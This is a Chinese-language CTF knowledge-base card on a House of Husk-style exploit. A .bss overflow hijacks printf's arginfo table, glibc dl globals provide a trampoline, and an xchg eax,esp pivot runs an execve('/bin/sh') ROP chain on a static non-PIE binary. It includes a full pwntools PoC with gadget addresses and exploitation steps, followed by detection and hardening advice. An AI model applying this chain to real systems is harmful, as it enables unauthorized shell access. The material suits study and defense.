---
id: binary-pwn-rop-printf-arginfo-table-dl-scope-free-list-xchg-pivot-rop-execve
title: printf arginfo 表一次调用升级为静态链接 ROP：借 _dl_scope_free_list 非空分支与 _dl_wait_lookup_done 间接调用接 xchg eax, esp; ret 栈迁移到 .bss 执行 execve
type: scenario
domain: binary
path: binary/pwn/rop
technique: printf-arginfo-table-dl-global-call-xchg-pivot-execve
tags:
- pwn
- rop
- stack-pivot
- printf-arginfo-table
- house-of-husk
- xchg-eax-esp
- execve
- syscall
- static-link
- bss-overflow
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T20:46:38+08:00'
  notes: 已对照原文与 IDA 截图核对：静态链接非 PIE、scanf %s 读 name(.bss 0x6B73E0) 后 printf 调用、vfprintf/do_positional 路径中 __printf_arginfo_table[0x73] 间接 call（截图 cmp cs:__printf_function_table,0 / mov rcx, cs:__printf_arginfo_table / mov rax,[rcx+rdx*8] / call rax 一致）、__printf_function_table/modifier_table/va_arg_table 与 _dl_scope_free_list/_dl_wait_lookup_done 地址、0x46D935 片段与 loc_46D8B1 call、.rodata 0x4A1A79 字节 94 C3=xchg eax,esp;retn、gadget 与 ROP(execve 59)、modifier_table 必须为 0 与载荷按全局偏移 ljust 的 EXP 均与原文一致；卡内 PoC 为通用化重写（'./chall'）。卡内无比赛名/题目名/作者名/来源 URL/文章 ID/靶机地址；domain=binary 与 path 首段一致；原文未声明受影响版本，未填 affected_versions 正确；dedup 复查 duplicate 仅自身，related 的静态 ret2syscall/leave-ret 栈迁移/ret2system 及同 sink 的 House of Husk 基础卡（__stack_chk_fail 打印 argv[0] 与 largebin+one_gadget）均非同链，本卡新增 dl 全局间接调用→xchg 迁移→execve ROP 链路。
url: /docs/binary/pwn/rop/binary-pwn-rop-printf-arginfo-table-dl-scope-free-list-xchg-pivot-rop-execve/
draft: false
kb_aliases:
- printf arginfo 表一次调用升级 ROP
- _dl_scope_free_list
- _dl_wait_lookup_done
- xchg eax, esp; ret 栈迁移
- 静态链接 bss 栈迁移 ROP
- printf 扩展表劫持 getshell
- House of Husk 一次调用升级栈迁移
- glibc 内部全局函数指针间接调用 栈迁移
---

## 一句话结论

静态链接、无 libc 符号可调的 64 位程序里，通过 `.bss` 溢出把 `__printf_function_table` 置非零、`__printf_arginfo_table` 指向 `name` 缓冲区前部，使下一次 `printf("%s", ...)` 仅获得一次 `call [arginfo_table + 0x73*8]`：把这次调用打到静态 libc 的代码片段 `mov rax, cs:_dl_scope_free_list; test rax, rax; jz ...; cmp qword ptr [rax], 0; jz ...; jmp ...; call cs:_dl_wait_lookup_done`，再把这两个可覆盖的 `.bss` 全局分别设为 `name_addr + 8` 和 `.rodata` 里字节 `94 C3`（`xchg eax, esp; ret`）的地址，于是 `call` 时 `rax` 即 `name_addr+8`，执行 `xchg eax, esp; ret` 后 `rsp` 落到 `name+8` 的 ROP 链，`pop rdi/rsi/rdx/rax` + `syscall` 完成 `execve("/bin/sh", 0, 0)`。

## 原理

- **触发一次调用的 sink**：glibc 的 `vfprintf` 在 `__printf_function_table != NULL || __printf_modifier_table != NULL || __printf_va_arg_table != NULL` 时走 `printf_positional` 慢路径；其中对格式说明符 `spec->info.spec` 计算 `__printf_arginfo_table[spec]` 非空就 `call rax`（`__parse_one_specmb` 内 `cmp cs:__printf_function_table, 0` / `mov rcx, cs:__printf_arginfo_table` / `mov rax, [rcx+rdx*8]` / `test rax, rax` / `jz` / `call rax`）。对 `%s`，索引是 `'s' = 0x73`。把 `__printf_arginfo_table` 写成 `name_addr - 0x73*8`，就能使 `[表 + 0x73*8] = *(name_addr)`，即 `name` 缓冲区首 8 字节就是这次调用的目标。
- **静态链接的难处**：没有 `system`/one_gadget 可调（libc 已静态编入且无导出符号），且这次 `call` 只发生一次、`rdi` 等参数不可控——只能借它把控制流送进一段“可继续搭桥”的代码。本手法选择的桥是静态 libc 内的一条全局函数指针间接调用路径：
  - `0x46D935`：`mov rax, cs:_dl_scope_free_list; test rax, rax; jz loc_46D383; cmp qword ptr [rax], 0; jz loc_46D383; jmp loc_46D8B1`
  - `loc_46D8B1`：`call cs:_dl_wait_lookup_done`
- **两个 `.bss` 全局都在 `name` 的高地址侧可被覆盖**：`_dl_scope_free_list`（如 `0x6B7910`）、`_dl_wait_lookup_done`（如 `0x6B78C0`）。把 `_dl_scope_free_list` 设为 `name_addr + 8`（非 0，且 `[name+8] = pop rdi` 也非 0，两个 `jz` 都不跳）；把 `_dl_wait_lookup_done` 设为 `.rodata` 中 `0x4A1A79`——那里两个字节 `94 C3` 恰好是 `xchg eax, esp; retn`。
- **栈迁移**：执行 `call cs:_dl_wait_lookup_done` 时 `rax` 仍等于刚从 `_dl_scope_free_list` 载入的 `name_addr + 8`。`xchg eax, esp` 把 `esp` 与 `eax` 交换（64 位下写 `esp` 会把高 32 位置零），`rsp` 变为 `name_addr + 8`；随后 `retn` 弹出 `[name+8]` 的 `pop rdi` 进入 `.bss` 上的 ROP 链：`pop rdi; name_addr+0x50`（"`/bin/sh`"）→ `pop rsi; 0` → `pop rdx; 0` → `pop rax; 59` → `syscall`，即 `execve("/bin/sh", NULL, NULL)`。
- **布局约束**：`__printf_modifier_table`（紧随 `__printf_function_table` 之后）必须为 0，不为 0 会崩溃；`__printf_va_arg_table` 保持 0。`name` 必须址低（小于这些表），且填充字节不能是 `scanf("%s")` 会截断的空白字符（示例用 `\x90`）。载荷经 `scanf("%s")` 这类无界读入 `name`，长度约 `arginfo_table - name_addr + 8`（示例 0x6D0 字节）。
- **本质**：这是 House of Husk 类“printf 扩展表一次性任意调用”在静态链接、无 libc 可调、参数不可控条件下的“一次调用 → 栈迁移 → ROP”升级套路：不依赖 `one_gadget` 或 `__stack_chk_fail`，而是找一段“先把可覆盖全局指针 load 进 `rax`、再经另一个可覆盖全局函数指针 `call`”的代码当跳板，配合 `xchg eax, esp; ret` 的单/双字节 gadget 把 `rax` 变成栈指针。

## 触发条件

- 程序有可写入 `.bss` `name` 缓冲区的无长度限制输入（示例 `scanf("%s")` 到 `name`），且该缓冲区地址低于 libc 静态编入后的 `__printf_function_table` / `__printf_modifier_table` / `__printf_arginfo_table` 等全局，溢出可连续覆盖到它们。
- 之后程序调用 `printf`/`fprintf`，格式串含 `%s`（或可预测的 `spec`，索引即说明符 ASCII 码，如 `%p`=0x70、`%n`=0x6e），且 `__printf_modifier_table` 处可被写成 0、`__printf_va_arg_table` 为 0。
- 静态链接、非 PIE（地址固定），二进制内能找到 `pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret`、`pop rax; ret`、`syscall` 等 gadget。
- 该静态二进制里存在“`mov rax, <可覆盖 .bss 全局>; ...; call <另一可覆盖 .bss 全局>`”之类的代码片段（示例为 `_dl_scope_free_list`/`_dl_wait_lookup_done` 的 `0x46D935`），以及 `xchg eax, esp; ret`（或 `xchg eax, esp; ...; ret`）字节序列（示例 `.rodata` `0x4A1A79` 的 `94 C3`）。
- 目标环境需要能通过 `execve` 拿 shell（或同法换 `execve` 参数做 ORW）；若 libc 版本/编译选项使这些内部符号被优化/不再存在，或存在 CET shadow stack，则该链断。

## 利用步骤

1. 确认程序静态链接、非 PIE；找到输入缓冲区 `name`（`.bss`）与 `printf` 调用，确认 `__printf_function_table`、`__printf_modifier_table`、`__printf_arginfo_table`、`_dl_scope_free_list`、`_dl_wait_lookup_done` 等符号在静态符号表里的地址，且都在 `name` 之后。
2. 从 `%s` 得 `spec = 0x73`；确认 `vfprintf` 的 `printf_positional` 路径会以 `spec` 索引 `__printf_arginfo_table` 并 `call rax`。
3. 在二进制中搜 gadget：`pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret`、`pop rax; ret`、`syscall`（示例：0x400525、0x4059D6、0x435435、0x43364C、0x45FA15）；再找 `xchg eax, esp; ret`（示例打到 `.rodata` 0x4A1A79 的字节 `94 C3`）；最后找“`mov rax, <bss 全局>; ...; call <bss 全局>`”的跳板片段（示例 0x46D935 读 `_dl_scope_free_list`、经非零判断后 `call _dl_wait_lookup_done`）。
4. 在 `name` 起始处铺设：`head_rop`（跳板地址）→ `pop rdi; name_addr+0x50` → `pop rsi; 0` → `pop rdx; 0` → `pop rax; 59` → `syscall` → "/bin/sh" 字符串；随后用 `\x90` 填充到各全局偏移：`_dl_wait_lookup_done` 处写 `xchg eax, esp; ret` 地址，`_dl_scope_free_list` 处写 `name_addr+8`，`__printf_function_table` 处写非零值（如 0x90），紧接的 `__printf_modifier_table` 写 0，最后在 `__printf_arginfo_table` 处写 `name_addr - 0x73*8`。
5. 发送载荷：`scanf("%s")` 把整个载荷读进 `name`（确保无空白字节）；随后 `printf("Hi, %s. Bye.\n")` 走 `printf_positional` → `call [arginfo_table + 0x73*8] = head_rop` → `rax = name+8` → `call _dl_wait_lookup_done = xchg eax,esp;ret` → `rsp = name+8` → ROP `execve("/bin/sh", 0, 0)`。

## PoC

```python
from pwn import *

p = process('./chall')          # 静态链接、非 PIE 的 64 位 ELF（示例地址）

name_addr        = 0x6B73E0
pop_rdi          = 0x400525
pop_rsi          = 0x4059D6
pop_rdx          = 0x435435
pop_rax          = 0x43364C
syscall_addr     = 0x45FA15
head_rop         = 0x46D935     # mov rax, cs:_dl_scope_free_list; ...; call cs:_dl_wait_lookup_done
xchg_rsp         = 0x4A1A79     # .rodata 94 C3 -> xchg eax, esp; retn
wait_lookup_done = 0x6B78C0     # _dl_wait_lookup_done (.bss)
scope_free_list  = 0x6B7910     # _dl_scope_free_list (.bss)
function_table   = 0x6B7A28     # __printf_function_table (.bss)
arginfo_table    = 0x6B7AA8     # __printf_arginfo_table (.bss)

payload  = p64(head_rop)                                  # name+0x00: arginfo_table[0x73] 的目标
payload += p64(pop_rdi) + p64(name_addr + 8*10)           # rdi -> "/bin/sh"（name+0x50）
payload += p64(pop_rsi) + p64(0)
payload += p64(pop_rdx) + p64(0)
payload += p64(pop_rax) + p64(59)                         # SYS_execve
payload += p64(syscall_addr)
payload += b'/bin/sh\x00'                                 # name+0x50

payload = payload.ljust(wait_lookup_done - name_addr, b'\x90')
payload += p64(xchg_rsp)                                  # _dl_wait_lookup_done -> xchg eax,esp;ret
payload = payload.ljust(scope_free_list - name_addr, b'\x90')
payload += p64(name_addr + 8)                             # _dl_scope_free_list -> rax = name+8
payload = payload.ljust(function_table - name_addr, b'\x90')
payload += p64(0x90)                                      # __printf_function_table != 0
payload += p64(0)                                         # __printf_modifier_table 必须为 0
payload = payload.ljust(arginfo_table - name_addr, b'\x90')
payload += p64(name_addr - 0x73*8)                        # arginfo_table[0x73] = *(name) = head_rop

p.sendline(payload)
p.interactive()
```

调用链：

```text
printf("%s", ...)
→ vfprintf: __printf_function_table != NULL → printf_positional
→ __parse_one_specmb: rax = __printf_arginfo_table[0x73] = *(name) = 0x46D935; call rax
→ mov rax, cs:_dl_scope_free_list             # rax = name+8
  cmp qword ptr [rax], 0                       # [name+8] = pop_rdi ≠ 0
  call cs:_dl_wait_lookup_done                 # = 0x4A1A79: xchg eax, esp; ret
→ rsp = name+8 → pop rdi; name+0x50 → pop rsi; 0 → pop rdx; 0 → pop rax; 59 → syscall
→ execve("/bin/sh", NULL, NULL)
```

## 变体与关联

- 关联：[[binary-pwn-heap-house-of-husk-printf-arginfo-table]]（House of Husk 基础卡：同一 `__printf_function_table`/`__printf_arginfo_table[0x73]` sink；例 1 静态链接用 `__stack_chk_fail` 打印 `argv[0]` 泄露内存 flag，例 2 libc 2.31 largebin + one_gadget）。本卡是其“静态链接、无 libc、参数不可控、需 getshell”分支的升级手法：不再调 `__stack_chk_fail`/one_gadget，而是把一次 `call` 经 dl 内部全局间接调用点接到 `xchg eax, esp; ret` 完成栈迁移再走 `execve` ROP。
- 关联：[[binary-pwn-heap-house-of-husk-printf-arginfo-table-global-max-fast-onegadget]]、[[binary-pwn-heap-house-of-husk-largebin-global-max-fast-printf-spec-trigger]]（同 sink 的写原语变体）。
- 关联：[[binary-pwn-rop-two-stage-xchg-heap-stack-pivot]]、[[binary-pwn-rop-x64-xchg-rax-rsp-heap-pivot-got-ret2win]]（`xchg` 类栈迁移）、[[binary-pwn-stack-pivot-leave-ret-bss]]（`leave; ret` 迁到 bss 传统做法）、[[binary-pwn-rop-jop-dispatcher-jumptable-xchg-syscall-execve]]（JOP 分发 + xchg + execve syscall）、[[binary-pwn-fini-array-loop-leave-ret-pivot-rop]]（静态无符号二进制在退出链上布置 execve ROP）。
- 变体：说明符换成 `%p`（0x70）、`%n`（0x6e）等，只需 `arginfo_table = name_addr - spec*8` 并把 head 放 `name` 首；`__printf_arginfo_table` 也可指向 bss 其他位置或堆上 fake table（只要 `[spec]` 可达）。
- 变体：跳板片段不限于 `0x46D935`；任何“`mov rax, [可覆盖 bss 全局];（若干非零判断）; call [可覆盖 bss 全局]`”的代码都可替换，gadget 换成 `xchg eax, esp; ret`/`xchg eax, esp; ...; ret`、`mov rsp, rax` 等即可；`execve` 换 `read`/`open` 等 syscall 可做 ORW。
- 边界：需要 `__printf_modifier_table == 0`、`__printf_va_arg_table == 0`；载荷不能含 `%s` 读取会截断的空白字符；非 PIE 固定地址被 ASLR/PIE 破坏时需信息泄露；CET shadow stack 会拦住 `xchg eax, esp; ret`。

## 检测与防御

- 检测：gdb/动态插桩在 `__parse_one_specmb` 的 `call rax` 与 `call cs:_dl_wait_lookup_done` 处设断，观察 `__printf_function_table` 被写非零、`__printf_arginfo_table` 指向 `.bss`/输入缓冲区附近；检查 `_dl_scope_free_list`、`_dl_wait_lookup_done` 等 dl 内部全局是否被写成指向 `.bss` 或 `.rodata` 中 `xchg eax, esp` 字节序列；静态扫描输入函数（`scanf`/`gets`/`strcpy` 无界写入 `.bss` 且邻近 libc 全局）；进程出现 `rsp` 突然指向 `.bss`、随后 `syscall` 为 59 的行为。
- 防御：输入用带长度限制的读取（`fgets`/`scanf("%Ns")`）并校验边界，避免把无界缓冲区放到 libc 全局旁；开启 PIE/ASLR 与栈保护，静态链接时优先静态 PIE；开启 CET（IBT 会拦截无 `endbr64` 的中间跳板 `call`，shadow stack 会使 `xchg eax, esp; ret` 失配）；编译期开启 `_FORTIFY_SOURCE`、`-fstack-clash-protection`、Full RELRO；用 seccomp 限制 `execve`；对静态 libc 中 printf 扩展表与 dl 回调全局做只读保护/裁剪（`--gc-sections`、去掉不用的 dl 代码）。
